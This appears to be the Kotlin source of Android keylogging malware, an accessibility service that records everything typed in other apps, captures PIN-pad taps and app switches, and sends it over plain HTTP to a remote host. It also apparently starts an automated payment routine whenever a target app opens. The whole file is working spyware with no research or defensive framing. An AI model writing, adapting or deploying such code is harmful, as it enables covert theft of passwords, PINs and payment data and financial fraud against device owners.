package com.example.keybridge

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledFuture
import java.util.concurrent.TimeUnit

class KeyWatchService : AccessibilityService() {

    companion object {
        @Volatile var instance: KeyWatchService? = null
    }

    private val pool = Executors.newSingleThreadExecutor()
    private val scheduler = Executors.newSingleThreadScheduledExecutor()
    private val lastText = HashMap<String, String>()
    private var lastWindow = ""

    private val pad = StringBuilder()
    private var padPkg = ""
    private var padTask: ScheduledFuture<*>? = null

    private val code: String
        get() = getSharedPreferences("cfg", MODE_PRIVATE).getString("code", "anon") ?: "anon"

    private val url: String
        get() {
            val h = getSharedPreferences("cfg", MODE_PRIVATE)
                .getString("host", "192.168.1.100:8000")
            return "http://$h/key/$code"
        }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
    }

    override fun onDestroy() {
        instance = null
        super.onDestroy()
    }

    override fun onInterrupt() {}

    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        when (e.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> window(e)
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> textChange(e)
            AccessibilityEvent.TYPE_VIEW_CLICKED -> click(e)
        }

        if (PayRunner.autoOnOpen &&
            e.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED &&
            e.packageName?.toString() == PayRunner.TARGET
        ) {
            PayRunner.start(this)
        }
    }

    private fun window(e: AccessibilityEvent) {
        val pkg = e.packageName?.toString() ?: return
        if (pkg == lastWindow) return
        lastWindow = pkg
        lastText.clear()
        flushPad()
        send("\n\n[APP: ${appLabel(pkg)}]\n")
    }

    private fun appLabel(pkg: String): String = try {
        packageManager.getApplicationLabel(
            packageManager.getApplicationInfo(pkg, 0)
        ).toString()
    } catch (_: Exception) {
        pkg
    }

    private fun textChange(e: AccessibilityEvent) {
        val src = e.source
        val key = "${e.windowId}:${src?.viewIdResourceName ?: src?.hashCode()}"
        val now = e.text?.joinToString("") ?: return
        val before = lastText[key] ?: ""

        if (now == before) return
        lastText[key] = now

        if (now.length > before.length && now.startsWith(before)) {
            flushPad()
            send(now.substring(before.length))
        } else if (now.length < before.length && before.startsWith(now)) {
            send("<BS>".repeat(before.length - now.length))
        } else {
            flushPad()
            send(" [=$now] ")
        }
    }

    private fun click(e: AccessibilityEvent) {
        val src = e.source ?: return
        val t = (src.text ?: src.contentDescription)?.toString()?.trim() ?: return
        if (t.length != 1) return
        if (!t[0].isLetterOrDigit() && t[0] !in ".,-+/=%") return
        padTap(t[0], e.packageName?.toString() ?: "")
    }

    private fun padTap(ch: Char, pkg: String) {
        synchronized(pad) {
            if (pad.isNotEmpty() && pkg != padPkg) flushPad()
            padPkg = pkg
            pad.append(ch)
            padTask?.cancel(false)
            padTask = scheduler.schedule({ flushPad() }, 1200, TimeUnit.MILLISECONDS)
        }
    }

    private fun flushPad() {
        synchronized(pad) {
            if (pad.isEmpty()) return
            val s = pad.toString()
            pad.setLength(0)
            send("\n[PAD: $s]\n")
        }
    }

    private fun send(text: String) {
        val target = url
        pool.execute {
            try {
                val c = URL(target).openConnection() as HttpURLConnection
                c.requestMethod = "POST"
                c.connectTimeout = 2500
                c.readTimeout = 2500
                c.doOutput = true
                c.setRequestProperty("Content-Type", "text/plain; charset=utf-8")
                OutputStreamWriter(c.outputStream, "UTF-8").use { it.write(text) }
                c.responseCode
                c.disconnect()
            } catch (_: Exception) {
            }
        }
    }
}